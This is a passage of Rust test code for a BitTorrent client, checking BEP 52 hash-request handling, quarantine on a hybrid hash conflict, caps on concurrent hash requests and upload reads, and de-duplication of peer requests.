    assert_eq!(disk_res, Ok(bt_disk::VerifyResult::MissingExpectedHash(0)));
    assert!(
        !swarm.picker.as_ref().is_some_and(|p| p.have_piece(0)),
        "unverified piece 0 must NOT be marked have"
    );

    // Swarm handles MissingExpectedHash by requesting BEP 52 HashRequest at piece layer.
    let miss_effects = swarm.on_piece_verified(0, disk_res, 1_250);
    let hash_req = miss_effects.iter().find_map(|eff| match eff {
        SwarmEffect::SendPeerCmd(
            _,
            PeerTxCmd::SendMessage(PeerMessage::HashRequest {
                pieces_root: pr,
                base_layer,
                index,
                length,
                proof_layers,
            }),
        ) => Some((*pr, *base_layer, *index, *length, *proof_layers)),
        _ => None,
    });
    let (req_root, base_layer, index, length, proof_layers) =
        hash_req.unwrap_or_else(|| panic!("expected HashRequest effect: {miss_effects:?}"));
    assert_eq!(req_root, pieces_root);
    assert_eq!(base_layer, 0);
    assert_eq!(index, 0);
    assert_eq!(length, 2);

    let proof_hashes = bt_core::layout::build_bep52_hashes_proof(
        32_768,
        16_384,
        &[h0, h1],
        None,
        bt_core::layout::Bep52HashQuery {
            base_layer,
            index,
            length,
            proof_layers,
        },
    )
    .unwrap_or_else(|| panic!("build proof failed"));

    let update_effects = swarm.on_peer_events(
        pk,
        vec![PeerWireEvent::Hashes {
            pieces_root,
            base_layer,
            index,
            length,
            proof_layers,
            hashes: proof_hashes,
        }],
        &clearnet,
        &IpBlocklist::new(),
        1_300,
    );
    let roots_opt = update_effects.iter().find_map(|eff| match eff {
        SwarmEffect::UpdateDiskV2PieceRoots {
            roots,
            verify_pieces,
            ..
        } => Some((roots.clone(), verify_pieces.clone())),
        _ => None,
    });
    let (roots, verify_pieces) =
        roots_opt.unwrap_or_else(|| panic!("expected UpdateDiskV2PieceRoots: {update_effects:?}"));
    assert_eq!(verify_pieces, vec![0]);

    disk.set_v2_piece_roots(tid, &roots)
        .unwrap_or_else(|e| panic!("set_v2_piece_roots failed: {e}"));
    let retry_res = bt_disk::DiskEngine::verify_piece(&disk, tid, 0).await;
    assert_eq!(retry_res, Ok(bt_disk::VerifyResult::V2Passed(0)));

    let _ = swarm.on_piece_verified(0, retry_res, 1_350);
    assert!(
        swarm.picker.as_ref().is_some_and(|p| p.have_piece(0)),
        "piece 0 must be marked have after BEP 52 piece layer verification succeeds"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn sec13_hybrid_hash_conflict_quarantines_without_seeding_or_looping() {
    let data = vec![0x5E_u8; 16_384];
    let v1_hash: [u8; 20] = Sha1::digest(&data).into();
    let v2_root: [u8; 32] = Sha256::digest(&data).into();
    let info = bt_bencode::BencodeValue::Dict({
        let mut d = BTreeMap::new();
        let mut leaf = BTreeMap::new();
        leaf.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(16_384));
        leaf.insert(
            b"pieces root".to_vec(),
            bt_bencode::BencodeValue::Bytes(v2_root.to_vec()),
        );
        let mut node = BTreeMap::new();
        node.insert(Vec::new(), bt_bencode::BencodeValue::Dict(leaf));
        let mut tree = BTreeMap::new();
        tree.insert(b"hybrid.bin".to_vec(), bt_bencode::BencodeValue::Dict(node));
        d.insert(b"file tree".to_vec(), bt_bencode::BencodeValue::Dict(tree));
        d.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(16_384));
        d.insert(b"meta version".to_vec(), bt_bencode::BencodeValue::Int(2));
        d.insert(
            b"name".to_vec(),
            bt_bencode::BencodeValue::Bytes(b"hybrid.bin".to_vec()),
        );
        d.insert(
            b"piece length".to_vec(),
            bt_bencode::BencodeValue::Int(16_384),
        );
        d.insert(
            b"pieces".to_vec(),
            bt_bencode::BencodeValue::Bytes(v1_hash.to_vec()),
        );
        d
    });
    let torrent = bt_bencode::encode_value(&bt_bencode::BencodeValue::Dict({
        let mut outer = BTreeMap::new();
        outer.insert(b"info".to_vec(), info);
        outer.insert(
            b"piece layers".to_vec(),
            bt_bencode::BencodeValue::Dict(BTreeMap::new()),
        );
        outer
    }));
    let metainfo =
        bt_metainfo::parse_torrent(&torrent).unwrap_or_else(|e| panic!("hybrid parse failed: {e}"));

    let (mut swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(89),
            generation: 1,
            local_peer_id: PeerId([3_u8; 20]),
            save_path: "/tmp/hybrid-conflict".to_owned(),
        },
        metainfo,
        None,
        Vec::new(),
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        2_000,
    )
    .unwrap_or_else(|e| panic!("swarm init failed: {e}"));

    let pk = PeerKey(1);
    let (tx, _rx) = tokio::sync::mpsc::channel(16);
    let _ = swarm.on_peer_connected(
        pk,
        SocketAddr::from(([198, 51, 100, 11], 51_413)),
        PeerTransportKind::Tcp,
        false,
        tx,
        2_050,
    );

    let eff = swarm.on_piece_verified(0, Ok(bt_disk::VerifyResult::HybridHashConflict(0)), 2_100);
    assert!(swarm.paused, "hybrid conflict must pause torrent");
    assert!(
        swarm.quarantine_reason.is_some(),
        "hybrid conflict must set quarantine_reason"
    );
    assert!(
        swarm.active_peers.is_empty(),
        "hybrid conflict must disconnect all peers"
    );
    assert!(
        !swarm.picker.as_ref().is_some_and(|p| p.have_piece(0)),
        "conflicting piece must NOT be marked have for seeding"
    );
    assert!(
        eff.iter()
            .any(|e| matches!(e, SwarmEffect::DisconnectPeer { .. }))
    );
    assert!(
        eff.iter()
            .any(|e| matches!(e, SwarmEffect::CancelDhtForTorrent(_)))
    );
    assert!(!eff.iter().any(|e| matches!(
        e,
        SwarmEffect::SendPeerCmd(_, PeerTxCmd::QueueRequest { .. })
    )));
}

#[test]
fn sec01_bep52_hash_request_bounds_ownership_and_v2_gating() {
    // 1. Bounds check BEFORE allocation: 0x4000_0000, non-pow2, unaligned, out-of-range, > piece_lvl.
    let file_len = 65_536_u64;
    let piece_len = 32_768_u32;
    let leaf = [0x11_u8; 32];
    let layers = [leaf, leaf];

    assert!(
        bt_core::layout::build_bep52_hashes_proof(
            file_len,
            piece_len,
            &layers,
            None,
            bt_core::layout::Bep52HashQuery {
                base_layer: 0,
                index: 0,
                length: 0x4000_0000,
                proof_layers: 0,
            },
        )
        .is_none()
    );
    assert!(
        bt_core::layout::validate_bep52_hash_request(
            file_len,
            piece_len,
            bt_core::layout::Bep52HashQuery {
                base_layer: 1,
                index: 0,
                length: 1, // forbidden when nodes_at_layer == 2
                proof_layers: 1,
            },
        )
        .is_err()
    );
    assert!(
        bt_core::layout::validate_bep52_hash_request(
            file_len,
            piece_len,
            bt_core::layout::Bep52HashQuery {
                base_layer: 2, // > piece_layer_level(32768) == 1
                index: 0,
                length: 1,
                proof_layers: 0,
            },
        )
        .is_err()
    );

    // 2. Ownership & supports_v2() gating on TorrentSwarm.
    let piece0 = vec![0x11_u8; 32_768];
    let piece1 = vec![0x22_u8; 32_768];
    let b0: [u8; 32] = Sha256::digest(piece0.get(..16_384).unwrap_or(&[])).into();
    let b1: [u8; 32] = Sha256::digest(piece0.get(16_384..).unwrap_or(&[])).into();
    let b2: [u8; 32] = Sha256::digest(piece1.get(..16_384).unwrap_or(&[])).into();
    let b3: [u8; 32] = Sha256::digest(piece1.get(16_384..).unwrap_or(&[])).into();
    let hash_pair = |l: [u8; 32], r: [u8; 32]| -> [u8; 32] {
        let mut h = Sha256::new();
        h.update(l);
        h.update(r);
        h.finalize().into()
    };
    let p0_root = hash_pair(b0, b1);
    let p1_root = hash_pair(b2, b3);
    let pieces_root = hash_pair(p0_root, p1_root);

    let mut leaf_d = BTreeMap::new();
    leaf_d.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(65_536));
    leaf_d.insert(
        b"pieces root".to_vec(),
        bt_bencode::BencodeValue::Bytes(pieces_root.to_vec()),
    );
    let mut node_d = BTreeMap::new();
    node_d.insert(Vec::new(), bt_bencode::BencodeValue::Dict(leaf_d));
    let mut tree_d = BTreeMap::new();
    tree_d.insert(b"two.bin".to_vec(), bt_bencode::BencodeValue::Dict(node_d));
    let mut info_d = BTreeMap::new();
    info_d.insert(
        b"file tree".to_vec(),
        bt_bencode::BencodeValue::Dict(tree_d),
    );
    info_d.insert(b"meta version".to_vec(), bt_bencode::BencodeValue::Int(2));
    info_d.insert(
        b"name".to_vec(),
        bt_bencode::BencodeValue::Bytes(b"two.bin".to_vec()),
    );
    info_d.insert(
        b"piece length".to_vec(),
        bt_bencode::BencodeValue::Int(32_768),
    );
    let mut layer_bytes = Vec::with_capacity(64);
    layer_bytes.extend_from_slice(&p0_root);
    layer_bytes.extend_from_slice(&p1_root);
    let mut outer_d = BTreeMap::new();
    outer_d.insert(b"info".to_vec(), bt_bencode::BencodeValue::Dict(info_d));
    let mut pl_d = BTreeMap::new();
    pl_d.insert(
        pieces_root.to_vec(),
        bt_bencode::BencodeValue::Bytes(layer_bytes),
    );
    outer_d.insert(
        b"piece layers".to_vec(),
        bt_bencode::BencodeValue::Dict(pl_d),
    );
    let metainfo = bt_metainfo::parse_torrent(&bt_bencode::encode_value(
        &bt_bencode::BencodeValue::Dict(outer_d),
    ))
    .unwrap_or_else(|e| panic!("v2 parse failed: {e}"));

    let (mut swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(91),
            generation: 1,
            local_peer_id: PeerId([9_u8; 20]),
            save_path: "/tmp/sec01".to_owned(),
        },
        metainfo,
        None,
        Vec::new(),
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("swarm init failed: {e}"));

    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let non_v2_pk = PeerKey(1);
    let (tx1, _rx1) = tokio::sync::mpsc::channel(8);
    let _ = swarm.on_peer_connected(
        non_v2_pk,
        SocketAddr::from(([198, 51, 100, 20], 51_413)),
        PeerTransportKind::Tcp,
        false,
        tx1,
        1_010,
    );
    let _ = swarm.on_peer_events(
        non_v2_pk,
        vec![PeerWireEvent::HandshakeCompleted(PeerHandshake::new(
            swarm.info_hashes.primary_v1_or_truncated(),
            PeerId([8_u8; 20]),
        ))],
        &clearnet,
        &IpBlocklist::new(),
        1_020,
    );
    // Mark piece 0 owned.
    let _ = swarm.on_piece_verified(0, Ok(bt_disk::VerifyResult::V2Passed(0)), 1_030);
    assert!(swarm.has_piece(0));
    assert!(!swarm.has_piece(1));

    // Non-v2 peer asking for owned piece 0 -> HashReject.
    let eff_non_v2 = swarm.on_peer_events(
        non_v2_pk,
        vec![PeerWireEvent::HashRequest {
            pieces_root,
            base_layer: 0,
            index: 0,
            length: 2,
            proof_layers: 1,
        }],
        &clearnet,
        &IpBlocklist::new(),
        1_040,
    );
    assert!(eff_non_v2.iter().any(|e| matches!(
        e,
        SwarmEffect::SendPeerCmd(_, PeerTxCmd::SendMessage(PeerMessage::HashReject { .. }))
    )));

    // v2 peer asking for UNOWNED piece 1 -> HashReject; for OWNED piece 0 -> ServeHashRequest.
    let v2_pk = PeerKey(2);
    let (tx2, _rx2) = tokio::sync::mpsc::channel(8);
    let _ = swarm.on_peer_connected(
        v2_pk,
        SocketAddr::from(([198, 51, 100, 21], 51_413)),
        PeerTransportKind::Tcp,
        false,
        tx2,
        1_050,
    );
    let _ = swarm.on_peer_events(
        v2_pk,
        vec![PeerWireEvent::HandshakeCompleted(
            PeerHandshake::new(
                swarm.info_hashes.primary_v1_or_truncated(),
                PeerId([7_u8; 20]),
            )
            .with_v2(true),
        )],
        &clearnet,
        &IpBlocklist::new(),
        1_060,
    );
    let eff_unowned = swarm.on_peer_events(
        v2_pk,
        vec![PeerWireEvent::HashRequest {
            pieces_root,
            base_layer: 0,
            index: 2,
            length: 2,
            proof_layers: 1,
        }],
        &clearnet,
        &IpBlocklist::new(),
        1_070,
    );
    assert!(eff_unowned.iter().any(|e| matches!(
        e,
        SwarmEffect::SendPeerCmd(_, PeerTxCmd::SendMessage(PeerMessage::HashReject { .. }))
    )));
    let eff_owned = swarm.on_peer_events(
        v2_pk,
        vec![PeerWireEvent::HashRequest {
            pieces_root,
            base_layer: 0,
            index: 0,
            length: 2,
            proof_layers: 1,
        }],
        &clearnet,
        &IpBlocklist::new(),
        1_080,
    );
    assert!(
        eff_owned
            .iter()
            .any(|e| matches!(e, SwarmEffect::ServeHashRequest { .. }))
    );
}

#[test]
fn sec01_hash_request_guard_caps_per_peer_and_per_shard_base_layer_zero() {
    use std::sync::atomic::AtomicUsize;
    use tokio::sync::Semaphore;

    let sem = Arc::new(Semaphore::new(
        bt_core::shard::SHARD_MAX_INFLIGHT_HASH_REQUESTS,
    ));
    let mut guards = Vec::new();
    for _ in 0..8 {
        let peer_cnt = Arc::new(AtomicUsize::new(0));
        let g1 = bt_core::shard::HashRequestGuard::try_acquire(&sem, &peer_cnt);
        let g2 = bt_core::shard::HashRequestGuard::try_acquire(&sem, &peer_cnt);
        let g3 = bt_core::shard::HashRequestGuard::try_acquire(&sem, &peer_cnt);
        assert!(g1.is_some());
        assert!(g2.is_some());
        assert!(
            g3.is_none(),
            "per-peer cap ({}) must reject 3rd concurrent HashRequest",
            bt_core::shard::PEER_MAX_INFLIGHT_HASH_REQUESTS
        );
        if let Some(a) = g1 {
            guards.push(a);
        }
        if let Some(b) = g2 {
            guards.push(b);
        }
    }
    assert_eq!(
        guards.len(),
        bt_core::shard::SHARD_MAX_INFLIGHT_HASH_REQUESTS
    );

    // 17th concurrent guard from a fresh peer must fail shard-wide cap.
    let peer9 = Arc::new(AtomicUsize::new(0));
    assert!(
        bt_core::shard::HashRequestGuard::try_acquire(&sem, &peer9).is_none(),
        "per-shard cap ({}) must reject 17th concurrent HashRequest",
        bt_core::shard::SHARD_MAX_INFLIGHT_HASH_REQUESTS
    );
    assert_eq!(peer9.load(std::sync::atomic::Ordering::Acquire), 0);

    // Dropping one guard releases both shard permit and peer counter cleanly.
    guards.pop();
    assert!(bt_core::shard::HashRequestGuard::try_acquire(&sem, &peer9).is_some());
}

#[test]
fn driver_seeding_over_300_blocks_dedup_and_clear_inbound() {
    use bt_core::peer_conn::{PeerDriverConfig, PeerWireDriver};
    use bt_wire::{PeerWireCodec, StandardWireCodec};

    let ih = InfoHashV1([0x44_u8; 20]);
    let local_hs = PeerHandshake::new(ih, PeerId([1_u8; 20])).with_fast(true);
    let remote_hs = PeerHandshake::new(ih, PeerId([2_u8; 20])).with_fast(true);
    let cfg = PeerDriverConfig {
        mse_policy: MsePolicy::Disabled,
        metadata_known: true,
        num_pieces: 350,
        piece_length: 16_384,
        total_length: 350 * 16_384,
        max_inbound_requests: 250,
        ..PeerDriverConfig::default()
    };
    let mut driver = PeerWireDriver::new_inbound(
        IpAddr::V4(Ipv4Addr::new(93, 184, 216, 35)),
        local_hs,
        &[ih],
        Some(ih),
        cfg,
        0,
    )
    .unwrap_or_else(|e| panic!("driver init failed: {e}"));
    let _ = driver
        .on_bytes(&remote_hs.to_bytes(), 1)
        .unwrap_or_else(|e| panic!("handshake failed: {e}"));
    driver
        .set_am_choking(false)
        .unwrap_or_else(|e| panic!("unchoke failed: {e}"));

    let mut codec = StandardWireCodec::default();
    let payload = vec![0x55_u8; 16_384];
    for p in 0..320_u32 {
        let mut frame = Vec::new();
        codec
            .encode(
                &PeerMessage::Request {
                    index: p,
                    begin: 0,
                    length: 16_384,
                },
                &mut frame,
            )
            .unwrap_or_else(|e| panic!("encode req failed: {e}"));
        let evs = driver
            .on_bytes(&frame, u64::from(p).saturating_add(10))
            .unwrap_or_else(|e| panic!("request {p} failed: {e}"));
        assert_eq!(evs.len(), 1);
        assert_eq!(driver.inbound_request_count(), 1);
        driver
            .send_message(&PeerMessage::Piece {
                index: p,
                begin: 0,
                data: payload.clone(),
            })
            .unwrap_or_else(|e| panic!("send piece failed: {e}"));
        assert_eq!(driver.inbound_request_count(), 0);
    }

    // 300 duplicate requests for (0, 0, 16_384) collapse cleanly to 1 pending request.
    let mut dup_frame = Vec::new();
    for _ in 0..300 {
        codec
            .encode(
                &PeerMessage::Request {
                    index: 0,
                    begin: 0,
                    length: 16_384,
                },
                &mut dup_frame,
            )
            .unwrap_or_else(|e| panic!("encode dup failed: {e}"));
    }
    let dup_evs = driver
        .on_bytes(&dup_frame, 500)
        .unwrap_or_else(|e| panic!("duplicate request batch failed: {e}"));
    assert_eq!(dup_evs.len(), 1);
    assert_eq!(driver.inbound_request_count(), 1);
    driver.clear_inbound_request(0, 0, 16_384);
    assert_eq!(driver.inbound_request_count(), 0);
}

#[tokio::test]
async fn shard_upload_concurrency_bound_sheds_above_cap() {
    use bt_core::DiskEngine;
    use bt_core::peer_conn::{ConnectionLimiter, PeerDriverConfig, PeerStream, PeerWireDriver};
    use bt_core::shard::{
        OutboundTransportPreference, SHARD_MAX_INFLIGHT_UPLOAD_READS, ShardCmd, ShardEnv,
        SwarmDisk, SwarmShard,
    };
    use bt_sim::VirtualStorage as _;
    use bt_wire::{PeerWireCodec as _, StandardWireCodec};
    use std::sync::atomic::{AtomicUsize, Ordering};
    use tokio::sync::Notify;

    struct BlockingReadDisk {
        inner: bt_disk::BtDiskEngine,
        in_flight: Arc<AtomicUsize>,
        peak: Arc<AtomicUsize>,
        reached_cap: Arc<Notify>,
        release: Arc<Notify>,
    }

    impl DiskEngine for BlockingReadDisk {
        fn write_block(
            &self,
            block: bt_disk::BlockRef,
            data: Arc<bt_disk::PooledBlock>,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.write_block(block, data)
        }
        fn verify_piece(
            &self,
            torrent: TorrentId,
            piece: u32,
        ) -> bt_sim::BoxFuture<'_, Result<bt_disk::VerifyResult, bt_disk::DiskError>> {
            self.inner.verify_piece(torrent, piece)
        }
        fn read_block(
            &self,
            block: bt_disk::BlockRef,
        ) -> bt_sim::BoxFuture<'_, Result<Arc<bt_disk::PooledBlock>, bt_disk::DiskError>> {
            let in_flight = Arc::clone(&self.in_flight);
            let peak = Arc::clone(&self.peak);
            let reached_cap = Arc::clone(&self.reached_cap);
            let release = Arc::clone(&self.release);
            let fut = self.inner.read_block(block);
            Box::pin(async move {
                let cur = in_flight.fetch_add(1, Ordering::AcqRel).saturating_add(1);
                let _ = peak.fetch_max(cur, Ordering::AcqRel);
                if cur >= SHARD_MAX_INFLIGHT_UPLOAD_READS {
                    reached_cap.notify_waiters();
                }
                release.notified().await;
                let res = fut.await;
                in_flight.fetch_sub(1, Ordering::AcqRel);
                res
            })
        }
        fn flush_piece(
            &self,
            torrent: TorrentId,
            piece: u32,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.flush_piece(torrent, piece)
        }
        fn check_missing_files(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<bool, bt_disk::DiskError>> {
            self.inner.check_missing_files(torrent)
        }
        fn move_storage(
            &self,
            torrent: TorrentId,
            new_save_path: String,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.move_storage(torrent, new_save_path)
        }
        fn delete_files(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.delete_files(torrent)
        }
        fn read_part(
            &self,
            torrent: TorrentId,
            piece: u32,
            offset: u32,
            len: u32,
        ) -> bt_sim::BoxFuture<'_, Result<Vec<u8>, bt_disk::DiskError>> {
            self.inner.read_part(torrent, piece, offset, len)
        }
        fn write_part<'a>(
            &'a self,
            torrent: TorrentId,
            piece: u32,
            offset: u32,
            data: &'a [u8],
        ) -> bt_sim::BoxFuture<'a, Result<(), bt_disk::DiskError>> {
            self.inner.write_part(torrent, piece, offset, data)
        }
        fn stats(&self) -> bt_disk::DiskStats {
            self.inner.stats()
        }
    }

    impl SwarmDisk for BlockingReadDisk {
        fn register_torrent_layout(
            &self,
            layout: bt_disk::TorrentStorageLayout,
        ) -> Result<(), bt_disk::DiskError> {
            self.inner.register_torrent(layout)
        }
        fn update_v2_piece_roots(
            &self,
            torrent: TorrentId,
            roots: &[(u32, [u8; 32])],
        ) -> Result<(), bt_disk::DiskError> {
            self.inner.set_v2_piece_roots(torrent, roots)
        }
        fn unregister_torrent_layout(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.unregister_torrent_layout(torrent)
        }
        fn allocate_write_slab(
            &self,
        ) -> bt_sim::BoxFuture<'_, Result<bt_disk::PooledBlock, bt_disk::DiskError>> {
            self.inner.allocate_write_slab()
        }
        fn flush_torrent_cache(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.flush_torrent_cache(torrent)
        }
        fn ensure_empty_torrent_files(
            &self,
            torrent: TorrentId,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.ensure_empty_torrent_files(torrent)
        }
        fn set_torrent_file_priorities(
            &self,
            torrent: TorrentId,
            priorities: Vec<u8>,
        ) -> bt_sim::BoxFuture<'_, Result<(), bt_disk::DiskError>> {
            self.inner.set_torrent_file_priorities(torrent, priorities)
        }
    }

    let clock = Arc::new(bt_sim::SimClock::new());
    let mut sim_disk = bt_sim::SimDisk::new(bt_sim::SimDiskConfig::default(), 707);
    sim_disk.set_mounted("/sim/upload-cap", true);
    let base_disk = bt_disk::BtDiskEngine::with_backend(
        bt_disk::DiskConfig::default(),
        Arc::new(bt_disk::SimStorageBackend::new(sim_disk)),
        clock.clone(),
    );
    let in_flight = Arc::new(AtomicUsize::new(0));
    let peak = Arc::new(AtomicUsize::new(0));
    let reached_cap = Arc::new(Notify::new());
    let release = Arc::new(Notify::new());
    let blocking_disk = Arc::new(BlockingReadDisk {
        inner: base_disk.clone(),
        in_flight: Arc::clone(&in_flight),
        peak: Arc::clone(&peak),
        reached_cap: Arc::clone(&reached_cap),
        release: Arc::clone(&release),
    });

    let piece_count = 40_u32;
    let total_len = usize::try_from(piece_count)
        .unwrap_or(40)
        .saturating_mul(16_384);
    let data = vec![0x33_u8; total_len];
    let mut pieces_bytes = Vec::new();
    for chunk in data.chunks(16_384) {
        let h: [u8; 20] = Sha1::digest(chunk).into();
        pieces_bytes.extend_from_slice(&h);
    }
    let mut info = BTreeMap::new();
    info.insert(
        b"length".to_vec(),
        bt_bencode::BencodeValue::Int(i64::try_from(total_len).unwrap_or(0)),
    );
    info.insert(
        b"name".to_vec(),
        bt_bencode::BencodeValue::Bytes(b"upload-cap.bin".to_vec()),
    );
    info.insert(
        b"piece length".to_vec(),
        bt_bencode::BencodeValue::Int(16_384),
    );
    info.insert(
        b"pieces".to_vec(),
        bt_bencode::BencodeValue::Bytes(pieces_bytes),
    );
    let raw_torrent = bt_bencode::encode_value(&bt_bencode::BencodeValue::Dict({
        let mut outer = BTreeMap::new();
        outer.insert(b"info".to_vec(), bt_bencode::BencodeValue::Dict(info));
        outer
    }));
    let metainfo = bt_metainfo::parse_torrent(&raw_torrent)
        .unwrap_or_else(|e| panic!("parse torrent failed: {e}"));

    let tid = TorrentId(707);
    let sim_harness = SimNetHarness::new(0x707);
    sim_harness.add_interface("eth0", vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 10))]);
    sim_harness.add_interface("peer0", vec![IpAddr::V4(Ipv4Addr::new(198, 51, 100, 77))]);
    let tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("tls failed: {e}"));
    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let transport: Arc<dyn NetTransport> =
        Arc::new(sim_harness.transport(clearnet.clone(), "eth0", tls.clone()));
    let peer_transport = sim_harness.transport(clearnet, "peer0", tls.clone());
    let (ev_tx, _ev_rx) = tokio::sync::broadcast::channel(64);
    let (meta_tx, _meta_rx) = tokio::sync::mpsc::channel(16);
    let state = Arc::new(
        bt_state::EphemeralStateStore::new().unwrap_or_else(|e| panic!("state init failed: {e}")),
    );
    let limiter = ConnectionLimiter::new(100, 100);
    let (_epoch_tx, epoch_rx) = tokio::sync::watch::channel(0_u64);
    let env = ShardEnv {
        shard_idx: 0,
        local_peer_id: PeerId([5_u8; 20]),
        default_config: SwarmInitConfig::default(),
        outbound_transport: OutboundTransportPreference::Tcp,
        clock: clock.clone(),
        transport: Arc::clone(&transport),
        utp_handle: None,
        disk: blocking_disk,
        state,
        tracker_client: None,
        dht_cmd_tx: None,
        dht_engine: None,
        private_info_hashes: Arc::new(parking_lot::RwLock::new(std::collections::HashSet::new())),
        lsd_cmd_tx: None,
        webseed_client: bt_core::webseed::WebSeedClient::new(
            Arc::clone(&transport),
            tls,
            bt_net::PrivacyPolicy::default(),
            bt_core::webseed::WebSeedConfig::default(),
        ),
        event_tx: ev_tx,
        metadata_notice_tx: meta_tx,
        limiter: Arc::clone(&limiter),
        rate_limiter: bt_core::SessionRateLimiter::new(clock.clone()),
        blocklist: Arc::new(parking_lot::RwLock::new(IpBlocklist::new())),
        debug_log: None,
        debug_log_enabled: Arc::new(std::sync::atomic::AtomicBool::new(false)),
        change_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
        parser_backend: Arc::new(bt_core::InProcessParser),
        index: Arc::new(parking_lot::RwLock::new(bt_core::TorrentIndex::new())),
        active_public_epoch: Arc::new(AtomicU64::new(0)),
        active_public_epoch_rx: epoch_rx,
        initial_public_tracker_key_secret: [0_u8; 32],
        passive_external_ip: Arc::new(parking_lot::Mutex::new(
            bt_net::PassiveExternalIpVoter::default(),
        )),
    };
    let (shard_tx, shard_handle) = SwarmShard::spawn(env);

    // Pre-populate disk with valid pieces and resume bitfield so swarm is seeding.
    let mut bf = bt_state::CompactBitfield::new(piece_count);
    for p in 0..piece_count {
        let _ = bf.set(p, true);
    }
    let mut resume = bt_state::TorrentResumeRecord::new(
        tid,
        metainfo.info_hashes,
        "/sim/upload-cap",
        piece_count,
    );
    resume.have_bitfield = bf.into_bytes();
    let ih_v1 = metainfo.info_hashes.primary_v1_or_truncated();
    let (add_tx, add_rx) = tokio::sync::oneshot::channel();
    let _ = shard_tx
        .send(ShardCmd::AddMetainfo {
            id: tid,
            generation: 1,
            save_path: "/sim/upload-cap".to_owned(),
            metainfo: Box::new(metainfo),
            resume: Some(Box::new(resume)),
            initial_peers: Vec::new(),
            config_override: None,
            initial_paused: false,
            reply: Some(add_tx),
        })
        .await;
    add_rx
        .await
        .unwrap_or_else(|e| panic!("add rx failed: {e}"))
        .unwrap_or_else(|e| panic!("add metainfo failed: {e}"));

    for p in 0..piece_count {
        let mut blk = bt_disk::PooledBlock::new_zeroed();
        if let Some(dst) = blk.as_mut_slice().get_mut(..16_384) {
            dst.fill(0x33);
        }
        base_disk
            .write_block(
                bt_disk::BlockRef {
                    torrent: tid,
                    piece: p,
                    offset: 0,
                    len: 16_384,
                },
                Arc::new(blk),
            )
            .await
            .unwrap_or_else(|e| panic!("write block failed: {e}"));
    }

    let mut listener = transport
        .listen_tcp(0)
        .await
        .unwrap_or_else(|e| panic!("listen failed: {e}"));
    let listen_port = listener
        .local_addr()
        .unwrap_or_else(|e| panic!("local addr failed: {e}"))
        .port();
    let (client_res, srv_res) = tokio::join!(
        peer_transport.connect_tcp(bt_net::TargetEndpoint::SocketAddr(SocketAddr::from((
            [93, 184, 216, 10],
            listen_port
        )))),
        listener.accept()
    );
    let mut client_stream = client_res.unwrap_or_else(|e| panic!("connect failed: {e}"));
    let (srv_stream, _) = srv_res.unwrap_or_else(|e| panic!("accept failed: {e}"));
    let peer_addr = SocketAddr::from(([198, 51, 100, 77], 51_413));
    let mut driver = PeerWireDriver::new_inbound(
        peer_addr.ip(),
        PeerHandshake::new(ih_v1, PeerId([5_u8; 20])).with_fast(true),
        &[ih_v1],
        None,
        PeerDriverConfig {
            mse_policy: MsePolicy::Disabled,
            metadata_known: true,
            num_pieces: piece_count,
            piece_length: 16_384,
            total_length: u64::try_from(total_len).unwrap_or(0),
            ..PeerDriverConfig::default()
        },
        1_000,
    )
    .unwrap_or_else(|e| panic!("driver init failed: {e}"));
    let remote_hs = PeerHandshake::new(ih_v1, PeerId([6_u8; 20])).with_fast(true);
    let _ = driver
        .on_bytes(&remote_hs.to_bytes(), 1_001)
        .unwrap_or_else(|e| panic!("driver handshake failed: {e}"));

    let trailing_events: Vec<PeerWireEvent> = (0..piece_count)
        .map(|p| PeerWireEvent::Request {
            index: p,
            begin: 0,
            length: 16_384,
            via_allowed_fast: true,
        })
        .collect();
    let permit = limiter
        .try_acquire_connection()
        .unwrap_or_else(|| panic!("permit failed"));
    let _ = shard_tx
        .send(ShardCmd::AttachInboundPeer {
            id: tid,
            generation: 1,
            inbound_public_epoch: 0,
            addr: peer_addr,
            transport: PeerTransportKind::Tcp,
            encrypted: false,
            stream: PeerStream::Tcp(srv_stream),
            driver: Box::new(driver),
            trailing_events,
            initial_bitfield: None,
            permit,
        })
        .await;

    let _ = tokio::time::timeout(std::time::Duration::from_secs(3), reached_cap.notified()).await;
    tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    assert_eq!(
        peak.load(Ordering::Acquire),
        SHARD_MAX_INFLIGHT_UPLOAD_READS,
        "concurrent upload reads must stay strictly capped at {SHARD_MAX_INFLIGHT_UPLOAD_READS}"
    );

    // Requests above the concurrency cap are not shed (`RejectRequest` / silent clear); they
    // stay queued and are served as reads finish. Keep releasing the disk so the queued tail can
    // complete, and require every block to arrive with the concurrency cap still intact.
    let release_pump = {
        let release = Arc::clone(&release);
        tokio::spawn(async move {
            loop {
                release.notify_waiters();
                tokio::time::sleep(std::time::Duration::from_millis(2)).await;
            }
        })
    };

    let mut codec = StandardWireCodec::default();
    let mut rx_buf: Vec<u8> = Vec::new();
    let mut skipped_hs = 0_usize;
